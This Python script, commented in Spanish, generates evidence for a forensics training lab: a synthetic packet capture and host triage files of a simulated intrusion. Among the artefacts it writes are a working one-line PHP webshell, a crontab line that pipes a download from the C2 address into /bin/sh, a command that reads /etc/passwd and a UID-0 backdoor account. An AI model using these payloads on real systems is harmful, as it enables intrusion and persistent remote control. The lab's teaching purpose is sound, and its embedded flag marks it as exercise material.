#!/usr/bin/env python3
"""Genera las evidencias del laboratorio forense (DFIR) sin dependencias externas.

Crea una captura de red realista de un incidente y un paquete de triaje de un
servidor Linux comprometido. El alumno las analiza con herramientas reales
(tshark, Sleuth Kit, YARA, grep...) dentro del contenedor.

Historia del incidente (fin de semana):
  - Un atacante externo (45.137.22.8) hace fuerza bruta por SSH contra el
    servidor web (10.10.20.15) y consigue entrar.
  - Sube una webshell PHP por HTTP y ejecuta comandos.
  - El servidor empieza a exfiltrar datos por DNS (dominio raro) y a comunicarse
    con un C2 (185.220.101.47) a intervalos regulares (beaconing).

Uso:  py -3 -I generar-evidencias.py <carpeta_salida>
"""
import os
import struct
import sys
import base64

# --------------------------------------------------------------------------- red
VICTIMA = "10.10.20.15"
ATACANTE = "45.137.22.8"
DNS = "10.10.20.2"
C2 = "185.220.101.47"
MAC_VIC = bytes.fromhex("020000000a15")
MAC_GW = bytes.fromhex("0200000000fe")


def ip2b(ip):
    return bytes(int(o) for o in ip.split("."))


def cksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack(f">{len(data)//2}H", data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


def eth(src, dst, payload, ethertype=0x0800):
    return dst + src + struct.pack(">H", ethertype) + payload


def ipv4(src, dst, proto, payload, ident=0):
    ver_ihl = 0x45
    total = 20 + len(payload)
    hdr = struct.pack(">BBHHHBBH4s4s", ver_ihl, 0, total, ident, 0x4000, 64, proto, 0, ip2b(src), ip2b(dst))
    hdr = hdr[:10] + struct.pack(">H", cksum(hdr)) + hdr[12:]
    return hdr + payload


def tcp(sport, dport, seq, ack, flags, payload=b"", window=64240):
    off = (5 << 4)
    hdr = struct.pack(">HHIIBBHHH", sport, dport, seq, ack, off, flags, window, 0, 0)
    return hdr + payload  # checksum 0: tshark no lo exige


def udp(sport, dport, payload):
    return struct.pack(">HHHH", sport, dport, 8 + len(payload), 0) + payload


# flags TCP
FIN, SYN, RST, PSH, ACK = 0x01, 0x02, 0x04, 0x08, 0x10


class Pcap:
    def __init__(self):
        self.recs = []

    def add(self, t, frame):
        usec = int((t - int(t)) * 1_000_000)
        self.recs.append(struct.pack(">IIII", int(t), usec, len(frame), len(frame)) + frame)

    def write(self, path):
        with open(path, "wb") as f:
            f.write(struct.pack(">IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))  # LINKTYPE_ETHERNET
            for r in self.recs:
                f.write(r)


# Funciones específicas por protocolo:
def tcp_seg(pcap, t, src, dst, smac, dmac, sport, dport, seq, ack, flags, payload=b"", ident=0):
    seg = tcp(sport, dport, seq, ack, flags, payload)
    pcap.add(t, eth(smac, dmac, ipv4(src, dst, 6, seg, ident)))


def udp_seg(pcap, t, src, dst, smac, dmac, sport, dport, payload, ident=0):
    seg = udp(sport, dport, payload)
    pcap.add(t, eth(smac, dmac, ipv4(src, dst, 17, seg, ident)))


def dns_query(name, qtype=16):
    # qtype 16 = TXT, 1 = A
    tid = 0x1234
    header = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    q = b"".join(struct.pack("B", len(p)) + p.encode() for p in name.split(".")) + b"\x00"
    q += struct.pack(">HH", qtype, 1)
    return header + q


def http_stream(pcap, t0, cport, request, response, ident_base):
    """Handshake + petición + respuesta + cierre, con seq/ack coherentes para que tshark reconstruya el HTTP."""
    cseq, sseq = 1000, 5000
    A, V = ATACANTE, VICTIMA
    # SYN, SYN-ACK, ACK
    tcp_seg(pcap, t0, A, V, MAC_GW, MAC_VIC, cport, 80, cseq, 0, SYN, ident=ident_base)
    tcp_seg(pcap, t0 + 0.01, V, A, MAC_VIC, MAC_GW, 80, cport, sseq, cseq + 1, SYN | ACK, ident=ident_base + 1)
    cseq += 1
    tcp_seg(pcap, t0 + 0.02, A, V, MAC_GW, MAC_VIC, cport, 80, cseq, sseq + 1, ACK, ident=ident_base + 2)
    sseq += 1
    # petición
    req = request.encode()
    tcp_seg(pcap, t0 + 0.03, A, V, MAC_GW, MAC_VIC, cport, 80, cseq, sseq, PSH | ACK, req, ident=ident_base + 3)
    cseq += len(req)
    # respuesta
    resp = response.encode()
    tcp_seg(pcap, t0 + 0.05, V, A, MAC_VIC, MAC_GW, 80, cport, sseq, cseq, PSH | ACK, resp, ident=ident_base + 4)
    sseq += len(resp)
    tcp_seg(pcap, t0 + 0.06, A, V, MAC_GW, MAC_VIC, cport, 80, cseq, sseq, ACK, ident=ident_base + 5)
    # cierre
    tcp_seg(pcap, t0 + 0.07, A, V, MAC_GW, MAC_VIC, cport, 80, cseq, sseq, FIN | ACK, ident=ident_base + 6)
    tcp_seg(pcap, t0 + 0.08, V, A, MAC_VIC, MAC_GW, 80, cport, sseq, cseq + 1, FIN | ACK, ident=ident_base + 7)


def generar_pcap(path):
    p = Pcap()
    base = 1_700_000_000  # sábado por la noche (epoch fijo para reproducibilidad)
    ident = 100

    # 1) Fuerza bruta SSH: 48 conexiones cortas desde el atacante al puerto 22
    t = base
    for i in range(48):
        cport = 40000 + i
        tcp_seg(p, t, ATACANTE, VICTIMA, MAC_GW, MAC_VIC, cport, 22, 1, 0, SYN, ident=ident); ident += 1
        tcp_seg(p, t + 0.01, VICTIMA, ATACANTE, MAC_VIC, MAC_GW, 22, cport, 9, 1, SYN | ACK, ident=ident); ident += 1
        tcp_seg(p, t + 0.02, ATACANTE, VICTIMA, MAC_GW, MAC_VIC, cport, 22, 2, 10, ACK, ident=ident); ident += 1
        # conexión que se corta enseguida (credenciales incorrectas)
        tcp_seg(p, t + 0.20, VICTIMA, ATACANTE, MAC_VIC, MAC_GW, 22, cport, 10, 2, RST, ident=ident); ident += 1
        t += 2.5  # un intento cada 2,5 s

    # 2) Intento nº 48: sesión que SÍ se mantiene (acceso conseguido)
    t_ok = t
    tcp_seg(p, t_ok, ATACANTE, VICTIMA, MAC_GW, MAC_VIC, 40100, 22, 1, 0, SYN, ident=ident); ident += 1
    tcp_seg(p, t_ok + 0.01, VICTIMA, ATACANTE, MAC_VIC, MAC_GW, 22, 40100, 9, 1, SYN | ACK, ident=ident); ident += 1
    tcp_seg(p, t_ok + 0.02, ATACANTE, VICTIMA, MAC_GW, MAC_VIC, 40100, 22, 2, 10, ACK, ident=ident); ident += 1
    for k in range(20):  # sesión larga con tráfico cifrado
        tcp_seg(p, t_ok + 1 + k * 3, ATACANTE, VICTIMA, MAC_GW, MAC_VIC, 40100, 22, 2 + k * 40, 10 + k * 40,
                PSH | ACK, os.urandom(40), ident=ident); ident += 1

    # 3) Subida de webshell por HTTP (POST con payload PHP legible) y ejecución
    t_web = t_ok + 90
    shell = "<?php system($_GET['c']); echo 'SH3LL-OK'; ?>"
    http_stream(p, t_web,
                50001,
                "POST /subidas/factura.php HTTP/1.1\r\nHost: portal.meseta.local\r\n"
                "User-Agent: curl/7.88.1\r\nContent-Type: application/x-php\r\n"
                f"Content-Length: {len(shell)}\r\n\r\n{shell}",
                "HTTP/1.1 200 OK\r\nServer: nginx/1.22.1\r\nContent-Length: 2\r\n\r\nok",
                ident); ident += 20
    for i, cmd in enumerate(["whoami", "id", "cat%20/etc/passwd", "uname%20-a"]):
        http_stream(p, t_web + 10 + i * 5, 50010 + i,
                    f"GET /subidas/factura.php?c={cmd} HTTP/1.1\r\nHost: portal.meseta.local\r\n"
                    "User-Agent: curl/7.88.1\r\n\r\n",
                    "HTTP/1.1 200 OK\r\nServer: nginx/1.22.1\r\nContent-Length: 8\r\n\r\nSH3LL-OK",
                    ident); ident += 20

    # 4) Exfiltración por DNS: 60 consultas TXT a subdominios codificados en base32
    t_dns = t_web + 60
    secreto = b"CP{exf1ltr4c10n_dns_d3t3ct4d4}" + b"-nomina-empleados-2026-confidencial"
    b32 = base64.b32encode(secreto).decode().lower().rstrip("=")
    trozos = [b32[i:i + 20] for i in range(0, len(b32), 20)]
    dport = 55000
    for i in range(60):
        trozo = trozos[i % len(trozos)]
        nombre = f"{trozo}{i:02d}.datos.estadisticas-meseta.com"
        udp_seg(p, t_dns + i * 1.0, VICTIMA, DNS, MAC_VIC, MAC_GW, dport + i, 53, dns_query(nombre, 16), ident=ident)
        ident += 1

    # 5) Beaconing a C2 cada 60 s exactos (10 balizas pequeñas)
    t_c2 = t_dns + 5
    for i in range(10):
        cport = 60000 + i
        tt = t_c2 + i * 60.0
        tcp_seg(p, tt, VICTIMA, C2, MAC_VIC, MAC_GW, cport, 443, 1, 0, SYN, ident=ident); ident += 1
        tcp_seg(p, tt + 0.03, C2, VICTIMA, MAC_GW, MAC_VIC, 443, cport, 1, 2, SYN | ACK, ident=ident); ident += 1
        tcp_seg(p, tt + 0.05, VICTIMA, C2, MAC_VIC, MAC_GW, cport, 443, 2, 2, PSH | ACK, os.urandom(32), ident=ident); ident += 1
        tcp_seg(p, tt + 0.5, VICTIMA, C2, MAC_VIC, MAC_GW, cport, 443, 34, 2, FIN | ACK, ident=ident); ident += 1

    p.write(path)
    return len(p.recs)


# ----------------------------------------------------------------- triaje de host
def generar_host(carpeta):
    os.makedirs(carpeta, exist_ok=True)
    base = 1_700_000_000

    def hora(off):
        import time
        return time.strftime("%b %d %H:%M:%S", time.gmtime(base + off))

    # auth.log: fuerza bruta + acceso correcto
    lineas = []
    for i in range(48):
        lineas.append(f"{hora(i*2.5)} srv-web01 sshd[{2000+i}]: Failed password for invalid user admin "
                      f"from {ATACANTE} port {40000+i} ssh2")
    toff = 48 * 2.5
    lineas.append(f"{hora(toff)} srv-web01 sshd[2100]: Accepted password for soporte from {ATACANTE} port 40100 ssh2")
    lineas.append(f"{hora(toff+1)} srv-web01 sshd[2100]: pam_unix(sshd:session): session opened for user soporte(uid=1001)")
    lineas.append(f"{hora(toff+120)} srv-web01 sudo:  soporte : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash")
    with open(os.path.join(carpeta, "auth.log"), "w") as f:
        f.write("\n".join(lineas) + "\n")

    # nginx access.log: subida y uso de la webshell
    acc = [
        f'{ATACANTE} - - [19/Dec/2026:22:14:02 +0000] "POST /subidas/factura.php HTTP/1.1" 200 2 "-" "curl/7.88.1"',
        f'{ATACANTE} - - [19/Dec/2026:22:14:12 +0000] "GET /subidas/factura.php?c=whoami HTTP/1.1" 200 8 "-" "curl/7.88.1"',
        f'{ATACANTE} - - [19/Dec/2026:22:14:17 +0000] "GET /subidas/factura.php?c=id HTTP/1.1" 200 8 "-" "curl/7.88.1"',
        f'{ATACANTE} - - [19/Dec/2026:22:14:22 +0000] "GET /subidas/factura.php?c=cat%20/etc/passwd HTTP/1.1" 200 8 "-" "curl/7.88.1"',
    ]
    # ruido legítimo
    for i in range(30):
        acc.insert(i, f'10.10.20.{50+i%20} - - [19/Dec/2026:2{i%2}:0{i%6}:11 +0000] '
                      f'"GET /index.html HTTP/1.1" 200 1734 "-" "Mozilla/5.0"')
    with open(os.path.join(carpeta, "nginx-access.log"), "w") as f:
        f.write("\n".join(acc) + "\n")

    # la webshell plantada en disco
    os.makedirs(os.path.join(carpeta, "var-www-subidas"), exist_ok=True)
    with open(os.path.join(carpeta, "var-www-subidas", "factura.php"), "w") as f:
        f.write("<?php system($_GET['c']); echo 'SH3LL-OK'; ?>\n")

    # crontab de persistencia
    with open(os.path.join(carpeta, "crontab-soporte.txt"), "w") as f:
        f.write("# m h dom mon dow command\n")
        f.write(f"*/5 * * * * /usr/bin/curl -s https://{C2}/p | /bin/sh >/dev/null 2>&1\n")

    # ps y ss en el momento de la captura
    with open(os.path.join(carpeta, "ps-aux.txt"), "w") as f:
        f.write("USER       PID %CPU %MEM   VSZ  COMMAND\n")
        f.write("www-data  2777  0.1  0.3  7654  php-cgi\n")
        f.write("soporte   2901  0.0  0.2  5432  /bin/sh -c curl -s https://185.220.101.47/p\n")
        f.write("root         1  0.0  0.1  1234  /sbin/init\n")
    with open(os.path.join(carpeta, "ss-tupan.txt"), "w") as f:
        f.write("Netid State  Local Address:Port   Peer Address:Port   Process\n")
        f.write(f"tcp   ESTAB  {VICTIMA}:49722       {C2}:443          users:((\"sh\",pid=2901))\n")

    # /etc/passwd con una cuenta de puerta trasera añadida
    with open(os.path.join(carpeta, "etc-passwd.txt"), "w") as f:
        f.write("root:x:0:0:root:/root:/bin/bash\n")
        f.write("soporte:x:1001:1001:Soporte:/home/soporte:/bin/bash\n")
        f.write("www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n")
        f.write("mantenimiento:x:0:0:backup:/root:/bin/bash\n")  # UID 0 sospechoso

    with open(os.path.join(carpeta, "LEEME.txt"), "w") as f:
        f.write(
            "Triaje de srv-web01 (10.10.20.15), recogido el domingo por la mañana.\n"
            "El servidor se comportó de forma extraña durante el fin de semana.\n"
            "Tienes auth.log, el access.log de nginx, la lista de procesos (ps),\n"
            "las conexiones (ss), el crontab del usuario soporte, /etc/passwd y el\n"
            "contenido de /var/www/subidas. Reconstruye lo que pasó y responde las\n"
            "preguntas de la sala.\n"
        )


if __name__ == "__main__":
    salida = sys.argv[1] if len(sys.argv) > 1 else "evidencias"
    red = os.path.join(salida, "red")
    host = os.path.join(salida, "host-srv-web01")
    os.makedirs(red, exist_ok=True)
    n = generar_pcap(os.path.join(red, "captura-incidente.pcap"))
    generar_host(host)
    print(f"pcap: {n} paquetes")
    print(f"evidencias en: {salida}")
